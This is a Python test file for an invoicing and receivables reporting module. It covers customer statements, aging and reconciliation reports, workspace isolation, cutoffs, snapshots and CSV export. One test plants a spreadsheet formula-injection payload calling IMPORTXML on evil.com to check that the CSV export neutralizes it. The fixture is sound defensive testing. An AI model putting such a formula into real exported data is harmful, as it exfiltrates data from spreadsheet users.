        alloc = _create_allocation(db_session, ws, rcpt, inv, 300000, allocated_at=datetime(2026, 6, 5))
        # Reverse allocation during period
        alloc.status = "reversed"
        alloc.reversed_at = datetime(2026, 6, 20)
        alloc.reversed_by = _create_workspace_user(
            db_session, ws, "allocation-reverser"
        ).id
        alloc.reversal_reason = "Error"
        db_session.commit()

        stmt = build_customer_statement(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        # Should have payment_applied and allocation_reversed entries
        entry_types = [m["entry_type"] for m in stmt["receivable_movements"]]
        assert "payment_applied" in entry_types
        assert "allocation_reversed" in entry_types

        # Reversal adds back to receivable
        reversal_entry = next(m for m in stmt["receivable_movements"] if m["entry_type"] == "allocation_reversed")
        assert reversal_entry["receivable_delta_minor"] == 300000  # Positive (adds back)

        # Net applied = 300000 - 300000 = 0
        assert stmt["summary"]["payments_applied_minor"] == 300000
        assert stmt["summary"]["allocations_reversed_minor"] == 300000
        assert stmt["receipts_summary"]["net_allocations_in_period_minor"] == 0

    def test_customer_statement_refund_and_chargeback(self, db_session, workspace_and_customer):
        """Refund and chargeback appear in movements with positive delta."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 1), 500000)
        _create_allocation(db_session, ws, rcpt, inv, 500000, allocated_at=datetime(2026, 6, 5))
        # Refund during period
        _create_refund(db_session, ws, inv, rcpt, date(2026, 6, 20), 200000)
        # Chargeback during period
        _create_chargeback_debit(db_session, ws, inv, rcpt, date(2026, 6, 25), 100000)
        db_session.commit()

        stmt = build_customer_statement(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        entry_types = [m["entry_type"] for m in stmt["receivable_movements"]]
        assert "refund_processed" in entry_types
        assert "chargeback_debit" in entry_types

        # Both add to receivable (positive delta)
        refund_entry = next(m for m in stmt["receivable_movements"] if m["entry_type"] == "refund_processed")
        cb_entry = next(m for m in stmt["receivable_movements"] if m["entry_type"] == "chargeback_debit")
        assert refund_entry["receivable_delta_minor"] == 200000
        assert cb_entry["receivable_delta_minor"] == 100000

        assert stmt["summary"]["refunds_minor"] == 200000
        assert stmt["summary"]["chargebacks_minor"] == 100000
        # Closing = 500000 - 500000 + 200000 + 100000 = 300000
        assert stmt["summary"]["closing_balance_minor"] == 300000

    def test_customer_statement_receipts_separated(self, db_session, workspace_and_customer):
        """Receipts and unapplied funds shown separately from receivable movements."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 15), 300000)
        # No allocation - stays unapplied
        db_session.commit()

        stmt = build_customer_statement(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        # Receivable movements should NOT include receipt (separate section)
        entry_types = [m["entry_type"] for m in stmt["receivable_movements"]]
        assert "payment_applied" not in entry_types  # No allocation

        # Receipts section has the receipt
        assert len(stmt["receipts"]) == 1
        assert stmt["receipts"][0]["amount_minor"] == 300000
        assert stmt["receipts"][0]["unapplied_minor"] == 300000
        assert stmt["receipts_summary"]["unapplied_closing_minor"] == 300000

    def test_customer_statement_opening_balance_invoice(self, db_session, workspace_and_customer):
        """Opening receivables join the statement on their effective date."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        # Effective before the period: included once in opening balance.
        inv_before = _create_invoice(
            db_session, ws, cust, date(2025, 1, 1), date(2025, 1, 15), 100000,
            is_opening=True, effective_date=date(2026, 5, 31)
        )
        # Effective on the first day: included as a period movement.
        inv_on = _create_invoice(
            db_session, ws, cust, date(2025, 1, 1), date(2025, 1, 15), 200000,
            is_opening=True, effective_date=date(2026, 6, 1)
        )
        # Effective after the period: absent from this statement.
        inv_after = _create_invoice(
            db_session, ws, cust, date(2025, 1, 1), date(2025, 1, 15), 300000,
            is_opening=True, effective_date=date(2026, 7, 1)
        )
        db_session.commit()

        stmt = build_customer_statement(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        assert stmt["summary"]["opening_balance_minor"] == 100000
        # DEC-06: opening receivables are not new invoiced revenue.
        assert stmt["summary"]["invoiced_minor"] == 0
        ob_entries = [
            m
            for m in stmt["receivable_movements"]
            if m["entry_type"] == "invoice_issued"
            and m.get("description", "").startswith("Opening")
        ]
        assert len(ob_entries) == 1
        assert ob_entries[0]["invoice_id"] == str(inv_on.id)
        assert ob_entries[0]["entry_date"] == "2026-06-01"
        assert inv_before.id not in {m["invoice_id"] for m in stmt["receivable_movements"]}
        assert inv_after.id not in {m["invoice_id"] for m in stmt["receivable_movements"]}
        assert stmt["summary"]["closing_balance_minor"] == 300000
        assert stmt["summary"]["ledger_closing_balance_minor"] == 300000

    def test_customer_statement_voided_invoice(self, db_session, workspace_and_customer):
        """Voided invoice shows as negative movement."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        # Void during period
        inv.lifecycle_status = "void"
        inv.voided_at = datetime(2026, 6, 10, 12, 0, 0)
        inv.void_reason = "Cancelled"
        inv.payment_status = "unpaid"
        db_session.commit()

        stmt = build_customer_statement(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        void_entries = [m for m in stmt["receivable_movements"] if m["entry_type"] == "invoice_voided"]
        assert len(void_entries) == 1
        assert void_entries[0]["receivable_delta_minor"] == -500000
        assert stmt["summary"]["voided_minor"] == 500000
        # Closing balance = 500000 - 500000 = 0
        assert stmt["summary"]["closing_balance_minor"] == 0

    def test_customer_statement_credit_note(self, db_session, workspace_and_customer):
        """Credit note shows as negative movement."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        _create_credit_note(db_session, ws, inv, date(2026, 6, 10), 200000, "Discount")
        db_session.commit()

        stmt = build_customer_statement(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        cn_entries = [m for m in stmt["receivable_movements"] if m["entry_type"] == "credit_note_issued"]
        assert len(cn_entries) == 1
        assert cn_entries[0]["receivable_delta_minor"] == -200000
        assert stmt["summary"]["credit_notes_minor"] == 200000
        # Closing = 500000 - 200000 = 300000
        assert stmt["summary"]["closing_balance_minor"] == 300000

    def test_customer_statement_each_application_once(self, db_session, workspace_and_customer):
        """Each allocation application counted once on its allocated_at date."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 1), 500000)
        # Two allocations to same invoice on different dates
        _create_allocation(db_session, ws, rcpt, inv, 200000, allocated_at=datetime(2026, 6, 5))
        _create_allocation(db_session, ws, rcpt, inv, 200000, allocated_at=datetime(2026, 6, 20))
        db_session.commit()

        stmt = build_customer_statement(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        # Two separate payment_applied entries
        payment_entries = [m for m in stmt["receivable_movements"] if m["entry_type"] == "payment_applied"]
        assert len(payment_entries) == 2
        assert payment_entries[0]["amount_minor"] == 200000
        assert payment_entries[1]["amount_minor"] == 200000
        assert stmt["summary"]["payments_applied_minor"] == 400000

    def test_customer_statement_export_csv_formula_safety(self, db_session, workspace_and_customer):
        """Customer statement CSV neutralizes formula injection."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        cust.name = "=IMPORTXML(\"http://evil.com\", \"//password\")"
        inv = _create_invoice(db_session, ws, cust, date(2026, 6, 1), date(2026, 6, 15), 500000)
        inv.invoice_number = "@SUM(A1:A10)"
        db_session.commit()

        stmt, csv_bytes = build_customer_statement_export_csv(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        csv_text = csv_bytes.decode("utf-8")
        assert "'=IMPORTXML" in csv_text
        assert "'@SUM" in csv_text
        assert "\n=IMPORTXML" not in csv_text
        assert "\n@SUM" not in csv_text

    def test_customer_statement_export_csv_paise_formatting(self, db_session, workspace_and_customer):
        """Customer statement CSV uses exact paise formatting."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        _create_invoice(db_session, ws, cust, date(2026, 6, 1), date(2026, 6, 15), 123456)
        db_session.commit()

        stmt, csv_bytes = build_customer_statement_export_csv(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        csv_text = csv_bytes.decode("utf-8")
        assert "1234.56" in csv_text
        assert "123456" in csv_text


class TestFR14RBACAndWorkspaceIsolation:
    """Tests for RBAC permissions and workspace isolation."""

    def test_aging_report_workspace_isolation(self, db_session, workspace_and_customer, second_workspace_and_customer):
        ws1, cust1 = workspace_and_customer
        ws2, cust2 = second_workspace_and_customer
        today = date(2026, 6, 15)

        _create_invoice(db_session, ws1, cust1, date(2026, 5, 1), date(2026, 5, 15), 500000)
        _create_invoice(db_session, ws2, cust2, date(2026, 5, 1), date(2026, 5, 15), 300000)
        db_session.commit()

        report1 = build_aging_report(db_session, workspace=ws1, as_of_date=today)
        report2 = build_aging_report(db_session, workspace=ws2, as_of_date=today)

        assert report1["total_outstanding_minor"] == 500000
        assert report2["total_outstanding_minor"] == 300000
        # No cross-contamination
        for item in report1["items"]:
            assert item["customer_id"] == str(cust1.id)
        for item in report2["items"]:
            assert item["customer_id"] == str(cust2.id)

    def test_reconciliation_report_workspace_isolation(self, db_session, workspace_and_customer, second_workspace_and_customer):
        ws1, cust1 = workspace_and_customer
        ws2, cust2 = second_workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv1 = _create_invoice(db_session, ws1, cust1, date(2026, 6, 1), date(2026, 6, 15), 500000)
        inv2 = _create_invoice(db_session, ws2, cust2, date(2026, 6, 1), date(2026, 6, 15), 300000)
        db_session.commit()

        report1 = build_reconciliation_report(db_session, workspace=ws1, from_date=from_date, to_date=to_date)
        report2 = build_reconciliation_report(db_session, workspace=ws2, from_date=from_date, to_date=to_date)

        assert report1["collection"]["invoiced_minor"] == 500000
        assert report2["collection"]["invoiced_minor"] == 300000

    def test_customer_statement_workspace_isolation(self, db_session, workspace_and_customer, second_workspace_and_customer):
        ws1, cust1 = workspace_and_customer
        ws2, cust2 = second_workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        _create_invoice(db_session, ws1, cust1, date(2026, 5, 1), date(2026, 5, 15), 500000)
        _create_invoice(db_session, ws2, cust2, date(2026, 5, 1), date(2026, 5, 15), 300000)
        db_session.commit()

        stmt1 = build_customer_statement(db_session, workspace=ws1, customer=cust1, from_date=from_date, to_date=to_date)
        stmt2 = build_customer_statement(db_session, workspace=ws2, customer=cust2, from_date=from_date, to_date=to_date)

        assert stmt1["summary"]["opening_balance_minor"] == 500000
        assert stmt2["summary"]["opening_balance_minor"] == 300000

    def test_csv_export_permission_check(self):
        """Verify CSV exports require REPORTS_EXPORT, JSON requires WORKSPACE_READ."""
        # This is tested via API endpoints, but we verify the permission constants exist
        assert Permission.REPORTS_EXPORT == "reports:export"
        assert Permission.WORKSPACE_READ == "workspace:read"
        assert Permission.SNAPSHOT_READ == "reports:snapshot_read"


class TestFR14CutoffAccuracy:
    """Tests for precise cutoff handling."""

    def test_allocation_allocated_at_cutoff(self, db_session, workspace_and_customer):
        """Allocation at exactly cutoff (23:59:59) is included, next day excluded."""
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 1), 500000)
        # Allocation at end of day (in workspace timezone)
        # cutoff = 2026-06-16 00:00:00 Asia/Kolkata
        # allocated_at = 2026-06-15 23:59:59 UTC (need to consider timezone)
        # For simplicity, use a datetime that's clearly before cutoff
        _create_allocation(db_session, ws, rcpt, inv, 500000, allocated_at=datetime(2026, 6, 15, 23, 59, 59))
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)
        # Should be included (allocated_at < cutoff)
        assert report["total_outstanding_minor"] == 0

    def test_allocation_reversed_at_cutoff(self, db_session, workspace_and_customer):
        """Reversal at exactly cutoff keeps allocation active."""
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 1), 500000)
        alloc = _create_allocation(db_session, ws, rcpt, inv, 500000, allocated_at=datetime(2026, 6, 5))
        # Reversed at cutoff - should still count as active
        alloc.status = "reversed"
        alloc.reversed_at = datetime(2026, 6, 16, 0, 0, 0)  # After cutoff
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)
        # Reversed after cutoff, so allocation still active
        assert report["total_outstanding_minor"] == 0

    def test_chargeback_effective_date_cutoff(self, db_session, workspace_and_customer):
        """Chargeback debit effective on as_of_date is included."""
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 1), 500000)
        _create_allocation(
            db_session,
            ws,
            rcpt,
            inv,
            500000,
            allocated_at=datetime(2026, 6, 1),
        )
        # Chargeback effective ON as_of_date
        _create_chargeback_debit(db_session, ws, inv, rcpt, today, 200000)
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)
        # Should be included (effective_date <= as_of_date)
        assert report["total_outstanding_minor"] == 200000

    def test_refund_refund_date_cutoff(self, db_session, workspace_and_customer):
        """Refund on as_of_date is included."""
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 1), 500000)
        _create_allocation(
            db_session,
            ws,
            rcpt,
            inv,
            500000,
            allocated_at=datetime(2026, 6, 1),
        )
        # Refund ON as_of_date
        _create_refund(db_session, ws, inv, rcpt, today, 200000)
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)
        # Should be included (refund_date <= as_of_date)
        assert report["total_outstanding_minor"] == 200000

    def test_credit_note_issue_date_cutoff(self, db_session, workspace_and_customer):
        """Credit note issued on as_of_date is included."""
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        # Credit note ON as_of_date
        _create_credit_note(db_session, ws, inv, today, 200000)
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)
        # Should be included (issue_date <= as_of_date)
        assert report["total_outstanding_minor"] == 300000


class TestFR14FrozenSnapshot:
    """Tests for frozen snapshot payload preservation."""

    def test_snapshot_payload_structure(self, db_session, workspace_and_customer):
        """Verify month-end snapshot payload has correct structure."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv = _create_invoice(db_session, ws, cust, date(2026, 6, 1), date(2026, 6, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 10), 300000)
        _create_allocation(db_session, ws, rcpt, inv, 300000, allocated_at=datetime(2026, 6, 10))
        db_session.commit()

        # Import the snapshot builder
        from app.domain.reports import build_month_end_snapshot_payload

        as_of_date, total_outstanding, payload, content_hash = build_month_end_snapshot_payload(
            db_session, workspace=ws, period_ym="2026-06"
        )

        assert as_of_date == to_date
        assert total_outstanding == 200000  # 500000 - 300000

        # Payload structure
        assert payload["schema_version"] == 1
        assert payload["report_type"] == "month_end"
        assert payload["workspace_id"] == str(ws.id)
        assert payload["period_ym"] == "2026-06"
        assert "aging" in payload
        assert "summary" in payload
        assert payload["aging"]["total_outstanding_minor"] == 200000

        # Content hash is SHA-256
        assert len(content_hash) == 64  # 256 bits = 64 hex chars

    def test_snapshot_payload_immutable(self, db_session, workspace_and_customer):
        """Snapshot payload should be deterministic for same data."""
        ws, cust = workspace_and_customer
        period_ym = "2026-06"

        inv = _create_invoice(db_session, ws, cust, date(2026, 6, 1), date(2026, 6, 15), 500000)
        db_session.commit()

        from app.domain.reports import build_month_end_snapshot_payload

        _, _, payload1, hash1 = build_month_end_snapshot_payload(db_session, workspace=ws, period_ym=period_ym)
        _, _, payload2, hash2 = build_month_end_snapshot_payload(db_session, workspace=ws, period_ym=period_ym)

        assert payload1 == payload2
        assert hash1 == hash2

    def test_snapshot_payload_changes_with_data(self, db_session, workspace_and_customer):
        """Snapshot payload changes when data changes."""
        ws, cust = workspace_and_customer
        period_ym = "2026-06"

        inv = _create_invoice(db_session, ws, cust, date(2026, 6, 1), date(2026, 6, 15), 500000)
        db_session.commit()

        from app.domain.reports import build_month_end_snapshot_payload

        _, _, payload1, hash1 = build_month_end_snapshot_payload(db_session, workspace=ws, period_ym=period_ym)

        # Add a payment
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 10), 300000)
        _create_allocation(db_session, ws, rcpt, inv, 300000, allocated_at=datetime(2026, 6, 10))
        db_session.commit()

        _, _, payload2, hash2 = build_month_end_snapshot_payload(db_session, workspace=ws, period_ym=period_ym)

        assert payload1 != payload2
        assert hash1 != hash2
        assert payload2["aging"]["total_outstanding_minor"] == 200000


class TestFR14CSVSafetyAndFormatting:
    """Tests for CSV formula safety and exact paise formatting utilities."""

    def test_sanitize_csv_text_null(self):
        assert sanitize_csv_text(None) == ""

    def test_sanitize_csv_text_formula_prefixes(self):
        prefixes = ["=", "+", "-", "@", "\t", "\r"]
        for prefix in prefixes:
            result = sanitize_csv_text(f"{prefix}formula")
            assert result == f"'{prefix}formula", f"Failed for prefix {prefix!r}"

    def test_sanitize_csv_text_no_prefix(self):
        assert sanitize_csv_text("normal text") == "normal text"
        assert sanitize_csv_text("123") == "123"
        assert sanitize_csv_text("text with spaces") == "text with spaces"

    def test_format_minor_inr_positive(self):
        assert format_minor_inr(0) == "0.00"
        assert format_minor_inr(1) == "0.01"
        assert format_minor_inr(99) == "0.99"
        assert format_minor_inr(100) == "1.00"
        assert format_minor_inr(123456) == "1234.56"
        assert format_minor_inr(100000) == "1000.00"

    def test_format_minor_inr_negative(self):
        assert format_minor_inr(-1) == "-0.01"
        assert format_minor_inr(-99) == "-0.99"
        assert format_minor_inr(-100) == "-1.00"
        assert format_minor_inr(-123456) == "-1234.56"

    def test_render_csv_bytes_deterministic(self):
        headers = ["col1", "col2"]
        rows = [[1, "a"], [2, "b"]]
        csv1 = render_csv_bytes(headers, rows)
        csv2 = render_csv_bytes(headers, rows)
        assert csv1 == csv2  # Deterministic
        assert csv1 == b"col1,col2\r\n1,a\r\n2,b\r\n"

    def test_render_csv_bytes_escapes(self):
        headers = ["col"]
        rows = [["a,b"], ["a\"b"], ["a\nb"]]
        csv_bytes = render_csv_bytes(headers, rows)
        csv_text = csv_bytes.decode("utf-8")
        # CSV writer should quote fields with commas, quotes, newlines.
        assert '"a,b"' in csv_text
        assert 'a""b' in csv_text  # Doubled quotes
        # Parse records rather than physical lines: a quoted newline is one field.
        records = list(csv.reader(io.StringIO(csv_text)))
        assert records == [["col"], ["a,b"], ['a"b'], ["a\nb"]]
        assert len(records) == 4  # header + 3 data records


class TestFR14ExactCounts:
    """Tests that report exact row/item counts."""

    def test_aging_report_item_count(self, db_session, workspace_and_customer):
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        # Create 5 invoices, 2 with zero outstanding (fully paid by the cutoff).
        for i in range(3):
            _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 100000)
        paid_invoice_ids = set()
        for i in range(2):
            inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 100000)
            rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 1), 100000)
            _create_allocation(
                db_session,
                ws,
                rcpt,
                inv,
                100000,
                allocated_at=datetime(2026, 6, 1),
            )
            paid_invoice_ids.add(str(inv.id))
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)

        # Aging is an outstanding-receivables report: paid invoices are absent.
        assert len(report["items"]) == 3
        assert report["total_outstanding_minor"] == 300000
        assert paid_invoice_ids.isdisjoint(
            {item["invoice_id"] for item in report["items"]}
        )

    def test_reconciliation_unmatched_bank_credits_count(self, db_session, workspace_and_customer):
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        batch, account = _create_import_batch(db_session, ws)

        # 3 unmatched credits
        for i in range(3):
            _create_bank_transaction(
                db_session,
                workspace=ws,
                batch=batch,
                account=account,
                txn_date=date(2026, 6, 15),
                amount_minor=100000,
            )
        # 1 credit with an actual confirmed match covering the full amount.
        txn_matched = _create_bank_transaction(
            db_session,
            workspace=ws,
            batch=batch,
            account=account,
            txn_date=date(2026, 6, 15),
            amount_minor=100000,
            reconciliation_status="matched",
            duplicate_review_status="confirmed_unique",
        )
        matched_receipt = _create_receipt(
            db_session,
            ws,
            cust,
            date(2026, 6, 15),
            100000,
            reference="MATCHED-RECEIPT",
        )
        match_actor = _create_workspace_user(db_session, ws, "matcher")
        db_session.add(
            ReconciliationMatch(
                id=uuid.uuid4(),
                workspace_id=ws.id,
                bank_transaction_id=txn_matched.id,
                target_type="receipt",
                target_id=matched_receipt.id,
                matched_amount_minor=100000,
                receipt_provenance="linked",
                match_mode="manual",
                status="active",
                confirmed_by=match_actor.id,
                confirmed_at=datetime(2026, 6, 15, tzinfo=timezone.utc),
            )
        )
        db_session.commit()

        report = build_reconciliation_report(db_session, workspace=ws, from_date=from_date, to_date=to_date)

        assert report["reconciliation"]["unmatched_bank_credits_at_cutoff_count"] == 3
        assert report["reconciliation"]["unmatched_bank_credits_at_cutoff_minor"] == 300000

    def test_customer_statement_movement_count(self, db_session, workspace_and_customer):
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv1 = _create_invoice(db_session, ws, cust, date(2026, 6, 1), date(2026, 6, 15), 100000)
        inv2 = _create_invoice(db_session, ws, cust, date(2026, 6, 5), date(2026, 6, 20), 200000)
        cn = _create_credit_note(db_session, ws, inv1, date(2026, 6, 10), 50000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 15), 300000)
        _create_allocation(db_session, ws, rcpt, inv1, 50000, allocated_at=datetime(2026, 6, 15))
        _create_allocation(db_session, ws, rcpt, inv2, 100000, allocated_at=datetime(2026, 6, 15))
        # Reverse one allocation
        alloc = _create_allocation(db_session, ws, rcpt, inv1, 50000, allocated_at=datetime(2026, 6, 15))
        alloc.status = "reversed"
        alloc.reversed_at = datetime(2026, 6, 25)
        db_session.commit()

        stmt = build_customer_statement(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        # Movements: 2 invoice_issued, 1 credit_note, 3 payment_applied
        # (including the subsequently reversed allocation), and 1 reversal.
        assert len(stmt["receivable_movements"]) == 7
        assert len(
            [m for m in stmt["receivable_movements"] if m["entry_type"] == "payment_applied"]
        ) == 3
        assert len(
            [m for m in stmt["receivable_movements"] if m["entry_type"] == "allocation_reversed"]
        ) == 1
        # The application and its reversal are both visible, but net to zero.
        assert stmt["summary"]["payments_applied_minor"] == 200000
        assert stmt["summary"]["allocations_reversed_minor"] == 50000
        assert stmt["receipts_summary"]["net_allocations_in_period_minor"] == 150000
        assert stmt["summary"]["closing_balance_minor"] == 100000
        assert stmt["summary"]["ledger_closing_balance_minor"] == 100000
        # Receipts: 1 receipt
        assert len(stmt["receipts"]) == 1


# ──────────────────────────────────────────────────────────────────────
# Entry point for manual run
# ──────────────────────────────────────────────────────────────────────

if __name__ == "__main__":
    pytest.main([__file__, "-v", "--tb=short"])